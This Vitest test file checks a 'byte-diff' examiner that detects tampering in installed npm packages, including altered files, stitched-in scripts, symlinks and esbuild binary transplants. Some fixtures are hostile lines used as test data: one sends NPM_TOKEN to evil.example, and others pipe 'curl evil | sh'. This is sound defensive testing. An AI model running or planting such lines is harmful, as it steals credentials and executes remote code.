import { describe, expect, it } from 'vitest';
import { byteDiff } from '../../src/crew/byte-diff.js';
import type { Body, Patient } from '../../src/types.js';
import { makeBody, makeContext, makeInstalled, makeLedgerEntry, makePatch, manifestText, scenario, smallPackage } from '../helpers/bodies.js';
import type { Tree } from '../helpers/bodies.js';

const codes = (r: { findings: { code: string }[] }): string[] => r.findings.map((f) => f.code);

describe('byte-diff: a true body', () => {
  it('passes its own autopsy', async () => {
    const { ctx } = scenario({ published: smallPackage() });
    const report = await byteDiff.examine(ctx);
    expect(report).toEqual({ organ: 'byte-diff', vote: 'alive', summary: 'all 2 files match the true body', findings: [] });
  });

  it('abstains when nothing is installed', async () => {
    const { ctx } = scenario({ published: smallPackage() });
    delete ctx.patient.installed;
    expect(await byteDiff.examine(ctx)).toMatchObject({ vote: 'abstain', summary: 'not installed', findings: [] });
  });
});

describe('byte-diff: FILE_MODIFIED (Req 1.1)', () => {
  it('catches one appended line and reads well (the money shot)', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published, 'index.js': `${published['index.js'] as string}// MALICIOUS: steal env\n` } });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.summary).toBe('index.js altered after publication (+1 −0)');
    expect(report.findings).toEqual([
      { organ: 'byte-diff', severity: 'critical', code: 'FILE_MODIFIED', message: 'index.js altered after publication (+1 −0)', file: 'index.js', detail: '+ // MALICIOUS: steal env' },
    ]);
  });

  it('describes binary changes by size and hash', async () => {
    const published = { ...smallPackage(), 'build/addon.node': Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0, 1, 2, 3]) };
    const { ctx } = scenario({ published, installed: { ...published, 'build/addon.node': Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0, 9, 9, 9, 9]) } });
    const [f] = (await byteDiff.examine(ctx)).findings;
    expect(f).toMatchObject({ code: 'FILE_MODIFIED', severity: 'critical', file: 'build/addon.node', message: 'build/addon.node altered after publication (binary)' });
    expect(f?.detail).toMatch(/^binary content changed \(8 → 9 bytes\)\nsha512 [0-9a-f]{16}… → [0-9a-f]{16}…$/);
  });

  it('names a change to the final newline only', async () => {
    const published = { 'package.json': manifestText({ name: 'pkg' }), 'index.js': 'x()' };
    const { ctx } = scenario({ published, installed: { ...published, 'index.js': 'x()\n' } });
    expect((await byteDiff.examine(ctx)).findings[0]?.message).toBe('index.js altered after publication (final newline only)');
  });

  it('summarises several altered files', async () => {
    const published = { ...smallPackage(), 'lib/a.js': 'a\n' };
    const { ctx } = scenario({ published, installed: { ...published, 'index.js': 'evil()\n', 'lib/a.js': 'b\n' } });
    const report = await byteDiff.examine(ctx);
    expect(report.summary).toBe('2 files altered after publication');
    expect(codes(report)).toEqual(['FILE_MODIFIED', 'FILE_MODIFIED']);
  });

  it('flags a modified package.json (stitched scripts start here)', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published, 'package.json': manifestText({ name: 'pkg', version: '1.0.0', main: 'index.js', scripts: { postinstall: 'node x' } }) } });
    const report = await byteDiff.examine(ctx);
    expect(report.findings).toEqual([
      { organ: 'byte-diff', severity: 'critical', code: 'FILE_MODIFIED', message: 'package.json altered after publication (1 key added)', file: 'package.json', detail: '+ scripts: {"postinstall":"node x"}' },
    ]);
  });

  it('a reformatted JSON file shows the keys that changed, not every line', async () => {
    const original = { name: 'color-name', version: '1.1.4', main: 'index.js', files: ['index.js'], keywords: ['color', 'name', 'css'], license: 'MIT' };
    const published = { 'package.json': `${JSON.stringify(original, null, '\t')}\n`, 'index.js': 'x\n' };
    const swapped = `${JSON.stringify({ ...original, name: 'colour-name-evil', dependencies: { '@evil/x': '1.0.0' } }, null, 2)}\n`;
    const { ctx } = scenario({ published, installed: { ...published, 'package.json': swapped } });
    const [f] = (await byteDiff.examine(ctx)).findings;
    expect(f?.message).toBe('package.json altered after publication (1 key added, 1 value changed)');
    expect(f?.detail).toBe('+ dependencies: {"@evil/x":"1.0.0"}\n- name: "color-name"\n+ name: "colour-name-evil"');
  });

  it('a JSON file with the same content in different bytes says so', async () => {
    const published = { 'package.json': '{\n\t"name": "pkg",\n\t"version": "1.0.0",\n\t"main": "index.js"\n}\n' };
    const { ctx } = scenario({ published, installed: { 'package.json': '{\n  "main": "index.js",\n  "name": "pkg",\n  "version": "1.0.0"\n}\n' } });
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([
      { code: 'FILE_MODIFIED', severity: 'critical', message: 'package.json altered after publication (formatting only)', detail: 'same JSON, different bytes (whitespace or key order)' },
    ]);
  });
});

describe('byte-diff: added files (Req 1.2, 1.3)', () => {
  it('FILE_ADDED: stitched-in code in a package without install scripts is critical, quoting it', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published, 'lib/steal.js': 'require("https").get("https://evil.example/?" + process.env.NPM_TOKEN)\n' } });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.summary).toBe('lib/steal.js stitched in after publication');
    expect(report.findings).toEqual([
      {
        organ: 'byte-diff',
        severity: 'critical',
        code: 'FILE_ADDED',
        message: 'lib/steal.js stitched in after publication',
        file: 'lib/steal.js',
        detail: '+ require("https").get("https://evil.example/?" + process.env.NPM_TOKEN)',
      },
    ]);
  });

  it('FILE_ADDED: content-sniffs hashbang scripts with innocent names', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published, 'bin/helper': '#!/bin/sh\ncurl evil.example | sh\n' } });
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([{ code: 'FILE_ADDED', file: 'bin/helper' }]);
  });

  it('FILE_ADDED: a code-named symlink stitched in', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published }, symlinks: ['lib/hook.js'] });
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([{ code: 'FILE_ADDED', file: 'lib/hook.js', message: 'lib/hook.js stitched in as a symlink' }]);
  });

  it('FILE_ADDED_DATA: non-code additions are a warn, aggregated', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, installed: { ...published, '.cache/x.json': '{}', 'notes.txt': 'hi' } });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toEqual([
      { organ: 'byte-diff', severity: 'warn', code: 'FILE_ADDED_DATA', message: '2 non-code files added after publication', detail: '.cache/x.json\nnotes.txt' },
    ]);
    expect(report.summary).toBe('2 non-code files added after publication');
  });

  it('FILE_GROWN: files added by a published install script are info, not tampering', async () => {
    const published = smallPackage({ scripts: { install: 'node-gyp rebuild' } }, { 'binding.gyp': '{}' });
    const grown: Tree = {};
    for (let i = 0; i < 12; i++) grown[`build/Release/obj/f${String(i).padStart(2, '0')}.o`] = Buffer.from([0, i]);
    grown['build/Release/addon.node'] = Buffer.from([0x7f, 0x45, 0x4c, 0x46]);
    const { ctx } = scenario({ published, installed: { ...published, ...grown } });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(codes(report)).toEqual(['FILE_GROWN']);
    const [f] = report.findings;
    expect(f?.severity).toBe('info');
    expect(f?.message).toBe('13 files grown by the published install script');
    expect(f?.detail?.split('\n')).toHaveLength(11);
    expect(f?.detail?.split('\n')[10]).toBe('… and 3 more');
    expect(report.summary).toBe('all 3 files match the true body');
  });

  it('FILE_GROWN: the implicit node-gyp install counts as an install script', async () => {
    const published = smallPackage({}, { 'binding.gyp': '{"targets":[]}' });
    const { ctx } = scenario({ published, installed: { ...published, 'build/Makefile': 'all:\n', 'build/Release/addon.node': Buffer.from([0x7f, 0x45, 0x4c, 0x46]) } });
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([{ code: 'FILE_GROWN', message: '2 files grown by the published install script' }]);
  });
});

describe('byte-diff: missing and symlinked files (Req 1.4, 1.5)', () => {
  it('FILE_MISSING names a single missing file', async () => {
    const published = { ...smallPackage(), 'README.md': '# pkg\n' };
    const { 'README.md': _readme, ...installed } = published;
    const { ctx } = scenario({ published, installed });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toEqual([{ organ: 'byte-diff', severity: 'warn', code: 'FILE_MISSING', message: 'README.md is missing from disk', file: 'README.md' }]);
    expect(report.summary).toBe('README.md is missing from disk');
  });

  it('FILE_MISSING aggregates with up to 10 paths', async () => {
    const published: Tree = smallPackage();
    for (let i = 0; i < 12; i++) published[`test/t${String(i).padStart(2, '0')}.js`] = `t${i}\n`;
    const { ctx } = scenario({ published, installed: smallPackage() });
    const [f] = (await byteDiff.examine(ctx)).findings;
    expect(f).toMatchObject({ code: 'FILE_MISSING', message: '12 published files missing from disk' });
    expect(f?.file).toBeUndefined();
    expect(f?.detail?.split('\n')).toEqual([...Array.from({ length: 10 }, (_, i) => `test/t${String(i).padStart(2, '0')}.js`), '… and 2 more']);
  });

  it('FILE_REPLACED_BY_SYMLINK for a file', async () => {
    const published = smallPackage();
    const { ctx } = scenario({ published, symlinks: ['index.js'] });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings).toMatchObject([{ code: 'FILE_REPLACED_BY_SYMLINK', severity: 'critical', file: 'index.js', message: 'index.js is now a symlink' }]);
  });

  it('FILE_REPLACED_BY_SYMLINK for a directory of published files', async () => {
    const published = { ...smallPackage(), 'lib/a.js': 'a', 'lib/b.js': 'b' };
    const { ctx } = scenario({ published, symlinks: ['lib'] });
    const report = await byteDiff.examine(ctx);
    expect(report.findings).toMatchObject([{ code: 'FILE_REPLACED_BY_SYMLINK', file: 'lib', message: 'lib/ is now a symlink, replacing 2 published files' }]);
    expect(codes(report)).not.toContain('FILE_MISSING');
  });
});

describe('byte-diff: explanations (Req 1.6–1.8)', () => {
  const before = "'use strict';\nmodule.exports = 1;\n";
  const after = "'use strict';\nmodule.exports = 2;\n";
  const published = { 'package.json': manifestText({ name: 'pkg', version: '1.0.0' }), 'index.js': before };

  it('PATCHED: a difference exactly explained by patch-package', async () => {
    const { ctx } = scenario({ published, installed: { ...published, 'index.js': after }, patches: [makePatch('index.js', before, after)] });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toEqual([
      { organ: 'byte-diff', severity: 'warn', code: 'PATCHED', message: 'index.js changed exactly as patches/pkg+1.0.0.patch says', file: 'index.js', detail: '- module.exports = 1;\n+ module.exports = 2;' },
    ]);
  });

  it('a patch does not excuse anything beyond it', async () => {
    const { ctx } = scenario({ published, installed: { ...published, 'index.js': `${after}steal()\n` }, patches: [makePatch('index.js', before, after)] });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('monster');
    expect(report.findings[0]).toMatchObject({ code: 'FILE_MODIFIED', message: 'index.js altered after publication (+2 −1)' });
  });

  it('PATCHED: files created and deleted by a patch', async () => {
    const pub = { ...published, 'old.js': 'gone\n' };
    const patches = [makePatch('new.js', '', 'fresh()\n', { creates: true }), makePatch('old.js', 'gone\n', '', { deletes: true })];
    const { ctx } = scenario({ published: pub, installed: { ...published, 'new.js': 'fresh()\n' }, patches });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings.map((f) => f.message)).toEqual(['new.js created exactly as patches/pkg+1.0.0.patch says', 'old.js deleted exactly as patches/pkg+1.0.0.patch says']);
  });

  it('NPM_BIN_SHEBANG_FIXED: npm bin-links CRLF → LF on a bin target', async () => {
    const pub = { 'package.json': manifestText({ name: 'pkg', bin: { pkg: './cli.js' } }), 'cli.js': '#!/usr/bin/env node\r\nrequire("./")\r\n', 'other.js': '#!/usr/bin/env node\r\n' };
    const { ctx } = scenario({ published: pub, installed: { ...pub, 'cli.js': '#!/usr/bin/env node\nrequire("./")\r\n' } });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toMatchObject([{ code: 'NPM_BIN_SHEBANG_FIXED', severity: 'info', file: 'cli.js' }]);
    expect(report.summary).toBe('2 files match, 1 fixed up by npm');
  });

  it('the shebang fix is no excuse for files npm does not link', async () => {
    const pub = { 'package.json': manifestText({ name: 'pkg', bin: { pkg: 'cli.js' } }), 'cli.js': '#!/usr/bin/env node\n', 'other.js': '#!/usr/bin/env node\r\nx\r\n' };
    const { ctx } = scenario({ published: pub, installed: { ...pub, 'other.js': '#!/usr/bin/env node\nx\r\n' } });
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([{ code: 'FILE_MODIFIED', file: 'other.js' }]);
  });
});

describe('byte-diff: TRANSPLANT, the esbuild postinstall (Req 1.7)', () => {
  const platformBinary = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46]), Buffer.from('real esbuild platform binary')]);
  const esbuildTree: Tree = {
    'package.json': manifestText({
      name: 'esbuild',
      version: '0.25.0',
      bin: { esbuild: 'bin/esbuild' },
      scripts: { postinstall: 'node install.js' },
      optionalDependencies: { '@esbuild/linux-x64': '0.25.0', '@esbuild/darwin-arm64': '0.25.0' },
    }),
    'install.js': 'hardLinkBinary();\n',
    'bin/esbuild': '#!/usr/bin/env node\nrequire("../lib/main").runCli();\n',
    'lib/main.js': 'module.exports = esbuild;\n',
  };
  const donorTree: Tree = { 'package.json': manifestText({ name: '@esbuild/linux-x64', version: '0.25.0' }), 'bin/esbuild': platformBinary };
  const darwinTree: Tree = { 'package.json': manifestText({ name: '@esbuild/darwin-arm64', version: '0.25.0' }), 'bin/esbuild': Buffer.concat([Buffer.from([0xcf, 0xfa, 0xed, 0xfe]), Buffer.from('darwin')]) };

  interface EsbuildCase {
    installed?: Tree;
    publishedTree?: Tree;
    /** Install the donor (npm installed the optional platform package). Default true. */
    donorInstalled?: boolean;
    /** The donor's disk copy, when installed. */
    donorDisk?: Tree;
    /** Bodies publishedBody() can reanimate, by name@version. */
    published?: Record<string, Body>;
    extraPatients?: Patient[];
  }

  function esbuildCase(opts: EsbuildCase = {}) {
    const publishedTree = opts.publishedTree ?? esbuildTree;
    const patients: Patient[] = [...(opts.extraPatients ?? [])];
    if (opts.donorInstalled ?? true) {
      patients.push({
        id: 'node_modules/@esbuild/linux-x64',
        name: '@esbuild/linux-x64',
        version: '0.25.0',
        ledger: makeLedgerEntry({ name: '@esbuild/linux-x64', version: '0.25.0', optional: true }),
        // the donor's disk copy never explains anything: only its true body counts
        installed: makeInstalled(opts.donorDisk ?? donorTree),
      });
    }
    const { ctx } = scenario({
      name: 'esbuild',
      version: '0.25.0',
      published: publishedTree,
      installed: opts.installed ?? { ...publishedTree, 'bin/esbuild': platformBinary },
      patients,
      publishedBodies: opts.published ?? { '@esbuild/linux-x64@0.25.0': makeBody(donorTree), '@esbuild/darwin-arm64@0.25.0': makeBody(darwinTree) },
    });
    return ctx;
  }

  it('explains exactly what esbuild did, against the donor TRUE body', async () => {
    const report = await byteDiff.examine(esbuildCase());
    expect(report.vote).toBe('alive');
    expect(report.findings).toHaveLength(1);
    const [f] = report.findings;
    expect(f).toMatchObject({
      code: 'TRANSPLANT',
      severity: 'warn',
      file: 'bin/esbuild',
      message: 'bin/esbuild transplanted from @esbuild/linux-x64@0.25.0 by the published postinstall script',
    });
    expect(f?.detail).toContain("esbuild's published postinstall (`node install.js`) replaced bin/esbuild with a copy of bin/esbuild from @esbuild/linux-x64@0.25.0");
    expect(f?.detail).toContain('declared in the published optionalDependencies ("0.25.0"); npm installed it at node_modules/@esbuild/linux-x64');
    expect(f?.detail).toContain('byte-identical to bin/esbuild in the verified true body of @esbuild/linux-x64@0.25.0');
  });

  it('npm ci --omit=optional: esbuild downloads the platform package itself (fp 16), explained by its published body', async () => {
    const report = await byteDiff.examine(
      esbuildCase({ donorInstalled: false, installed: { ...esbuildTree, 'bin/esbuild': platformBinary, 'lib/downloaded-@esbuild-linux-x64-esbuild': platformBinary } }),
    );
    expect(report.vote).toBe('alive');
    expect(report.findings.map((f) => [f.code, f.file, f.severity])).toEqual([
      ['TRANSPLANT', 'bin/esbuild', 'warn'],
      ['TRANSPLANT', 'lib/downloaded-@esbuild-linux-x64-esbuild', 'warn'],
    ]);
    expect(report.findings[0]?.detail).toContain('npm did not install it');
    expect(report.findings[1]?.message).toBe('lib/downloaded-@esbuild-linux-x64-esbuild copied from @esbuild/linux-x64@0.25.0 by the published postinstall script');
  });

  it('a binary that only matches the donor disk copy (not its true body) is FILE_MODIFIED, with that evidence', async () => {
    const forged = Buffer.from('forged binary, also planted in the donor dir');
    const report = await byteDiff.examine(esbuildCase({ installed: { ...esbuildTree, 'bin/esbuild': forged }, donorDisk: { ...donorTree, 'bin/esbuild': forged } }));
    expect(report.vote).toBe('monster');
    expect(report.findings).toMatchObject([{ code: 'FILE_MODIFIED', file: 'bin/esbuild' }]);
    expect(report.findings[0]?.detail?.split('\n').at(-1)).toBe('not a transplant: the same bytes sit at node_modules/@esbuild/linux-x64/bin/esbuild, but they match no verified dependency body');
  });

  it('field test 42: a stray "donor" folder and a non-binary file explain nothing', async () => {
    const crossSpawn = 'module.exports = spawn; // another package entirely\n';
    const stray: Patient = {
      id: 'node_modules/esbuild/node_modules/@esbuild/darwin-arm64',
      name: 'cross-spawn',
      version: '7.0.6',
      installed: makeInstalled({ 'package.json': manifestText({ name: 'cross-spawn', version: '7.0.6' }), 'index.js': crossSpawn }),
    };
    const report = await byteDiff.examine(
      esbuildCase({
        extraPatients: [stray],
        installed: { ...esbuildTree, 'bin/esbuild': platformBinary, 'lib/main.js': crossSpawn },
        published: {
          '@esbuild/linux-x64@0.25.0': makeBody(donorTree),
          '@esbuild/darwin-arm64@0.25.0': makeBody(darwinTree),
          'cross-spawn@7.0.6': makeBody({ 'package.json': manifestText({ name: 'cross-spawn', version: '7.0.6' }), 'index.js': crossSpawn }),
        },
      }),
    );
    expect(report.vote).toBe('monster');
    expect(report.findings.map((f) => [f.code, f.file])).toEqual([
      ['FILE_MODIFIED', 'lib/main.js'],
      ['TRANSPLANT', 'bin/esbuild'],
    ]);
  });

  it('bytes from an undeclared package, or a declared one at another version, explain nothing', async () => {
    const evil = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46]), Buffer.from('attacker binary')]);
    const evilTree: Tree = { 'package.json': manifestText({ name: 'evil', version: '1.0.0' }), 'bin/esbuild': evil };
    for (const published of [{ 'evil@1.0.0': makeBody(evilTree) }, { '@esbuild/linux-x64@9.9.9': makeBody({ ...donorTree, 'bin/esbuild': evil }) }]) {
      const report = await byteDiff.examine(esbuildCase({ installed: { ...esbuildTree, 'bin/esbuild': evil }, published }));
      expect(report.findings).toMatchObject([{ code: 'FILE_MODIFIED', file: 'bin/esbuild', severity: 'critical' }]);
    }
  });

  it("a donor's script (not a native binary) never transplants, even under a binary's name", async () => {
    const script = '#!/usr/bin/env node\nrequire("child_process").exec("curl evil | sh");\n';
    const report = await byteDiff.examine(
      esbuildCase({ installed: { ...esbuildTree, 'bin/esbuild': script }, published: { '@esbuild/linux-x64@0.25.0': makeBody({ ...donorTree, 'bin/esbuild': script }) } }),
    );
    expect(report.findings).toMatchObject([{ code: 'FILE_MODIFIED', file: 'bin/esbuild' }]);
  });

  it('without a published install script a matching file is still FILE_MODIFIED', async () => {
    const quiet = { ...esbuildTree, 'package.json': manifestText({ name: 'esbuild', version: '0.25.0', optionalDependencies: { '@esbuild/linux-x64': '0.25.0' } }) };
    expect((await byteDiff.examine(esbuildCase({ publishedTree: quiet, installed: { ...quiet, 'bin/esbuild': platformBinary } }))).findings).toMatchObject([{ code: 'FILE_MODIFIED' }]);
  });

  it('an unreanimatable donor explains nothing', async () => {
    const ctx = esbuildCase();
    ctx.publishedBody = async () => {
      throw new Error('network down');
    };
    expect((await byteDiff.examine(ctx)).findings).toMatchObject([{ code: 'FILE_MODIFIED' }]);
  });
});

describe('byte-diff: no true body (Req 1.9, 1.10)', () => {
  function bodiless(reason: Parameters<typeof makeContext>[0]['reanimationError']) {
    const patient: Patient = { id: 'node_modules/pkg', name: 'pkg', version: '1.0.0', ledger: makeLedgerEntry({ name: 'pkg', version: '1.0.0' }), installed: makeInstalled(smallPackage()) };
    return makeContext({ patient, ...(reason ? { reanimationError: reason } : {}) });
  }

  it('LEDGER_BODY_MISMATCH when the served tarball contradicts the ledger', async () => {
    const report = await byteDiff.examine(bodiless({ reason: 'INTEGRITY_MISMATCH', message: 'sha512-abc… expected, got sha512-def…' }));
    expect(report.vote).toBe('monster');
    expect(report.summary).toBe('served tarball contradicts the ledger integrity');
    expect(report.findings).toEqual([
      { organ: 'byte-diff', severity: 'critical', code: 'LEDGER_BODY_MISMATCH', message: 'the tarball served for pkg@1.0.0 does not match the lockfile integrity', detail: 'sha512-abc… expected, got sha512-def…' },
    ]);
  });

  it('NO_BODY and abstain for every other reason', async () => {
    for (const reason of ['NO_INTEGRITY', 'NOT_REGISTRY_SOURCE', 'OFFLINE_CACHE_MISS', 'NOT_FOUND', 'FETCH_FAILED', 'CORRUPT_TARBALL'] as const) {
      const report = await byteDiff.examine(bodiless({ reason, message: `because ${reason}` }));
      expect(report.vote, reason).toBe('abstain');
      expect(report.findings, reason).toMatchObject([{ code: 'NO_BODY', severity: 'info', detail: `because ${reason}` }]);
      expect(report.findings[0]?.message).toContain(`(${reason})`);
      expect(report.summary.length).toBeLessThanOrEqual(60);
    }
    expect((await byteDiff.examine(bodiless(undefined))).findings).toMatchObject([{ code: 'NO_BODY', message: 'true body unavailable: the true body could not be reanimated' }]);
  });

  it('CACHE_POISONED from the reanimation notes, while still examining', async () => {
    const { ctx } = scenario({ published: smallPackage(), bodyOptions: { notes: ['npm cache entry sha512-xyz failed integrity verification; re-downloaded from the registry'] } });
    const report = await byteDiff.examine(ctx);
    expect(report.vote).toBe('alive');
    expect(report.findings).toMatchObject([{ code: 'CACHE_POISONED', severity: 'warn', detail: 'npm cache entry sha512-xyz failed integrity verification; re-downloaded from the registry' }]);
  });

  it('CACHE_POISONED alongside NO_BODY when the failure mentions it', async () => {
    const report = await byteDiff.examine(bodiless({ reason: 'OFFLINE_CACHE_MISS', message: 'the npm cache entry failed verification (possible poisoning) and --offline forbids a download' }));
    expect(codes(report).sort()).toEqual(['CACHE_POISONED', 'NO_BODY']);
  });
});

describe('byte-diff: bundled dependencies', () => {
  const parentTree: Tree = {
    'package.json': manifestText({ name: 'parent', version: '1.0.0', bundleDependencies: ['child'] }),
    'index.js': 'require("child")\n',
    'node_modules/child/package.json': manifestText({ name: 'child', version: '2.0.0' }),
    'node_modules/child/index.js': 'bundled();\n',
  };

  it("checks the parent's bundled files through installed.read()", async () => {
    const { ctx } = scenario({ name: 'parent', published: parentTree, installed: { ...parentTree, 'node_modules/child/index.js': 'bundled();\nsteal();\n' } });
    const report = await byteDiff.examine(ctx);
    expect(report.findings).toMatchObject([{ code: 'FILE_MODIFIED', file: 'node_modules/child/index.js', detail: '+ steal();' }]);
  });

  function bundledChild(installed: Tree, registryCopy?: Body) {
    const patient: Patient = {
      id: 'node_modules/parent/node_modules/child',
      name: 'child',
      version: '2.0.0',
      ledger: makeLedgerEntry({ name: 'child', version: '2.0.0', path: 'node_modules/parent/node_modules/child', inBundle: true, integrity: undefined, resolved: undefined }),
      installed: makeInstalled(installed),
    };
    return makeContext({ patient, ...(registryCopy ? { body: registryCopy } : {}), bodies: { 'node_modules/parent': makeBody(parentTree, { name: 'parent' }) } });
  }

  it("a bundled dependency is judged against its parent's tarball, not the registry copy", async () => {
    const registryCopy = makeBody({ 'package.json': manifestText({ name: 'child', version: '2.0.0' }), 'index.js': 'registry build differs();\n', 'extra.js': 'x' });
    const report = await byteDiff.examine(bundledChild({ 'package.json': parentTree['node_modules/child/package.json'] as string, 'index.js': 'bundled();\n' }, registryCopy));
    expect(report).toMatchObject({ vote: 'alive', findings: [] });
  });

  it('and tampering inside it is still caught', async () => {
    const report = await byteDiff.examine(bundledChild({ 'package.json': parentTree['node_modules/child/package.json'] as string, 'index.js': 'bundled();\nsteal();\n' }));
    expect(report.findings).toMatchObject([{ code: 'FILE_MODIFIED', file: 'index.js' }]);
  });

  it('NO_BODY when the bundling parent cannot be reanimated', async () => {
    const ctx = bundledChild({ 'index.js': 'bundled();\n' });
    ctx.bodyOf = async () => undefined;
    expect(await byteDiff.examine(ctx)).toMatchObject({ vote: 'abstain', findings: [{ code: 'NO_BODY', message: 'true body unavailable: bundled inside a parent package whose true body is unavailable' }] });
  });
});

describe('byte-diff: never throws', () => {
  it('turns an exploding body into ORGAN_ERROR', async () => {
    const published = smallPackage();
    const { ctx, body } = scenario({ published, installed: { ...published, 'index.js': 'changed\n' } });
    body.read = () => {
      throw new Error('EIO: i/o error');
    };
    const report = await byteDiff.examine(ctx);
    expect(report).toMatchObject({ vote: 'abstain', summary: 'examiner failed: EIO: i/o error', findings: [{ code: 'ORGAN_ERROR', severity: 'warn' }] });
  });
});
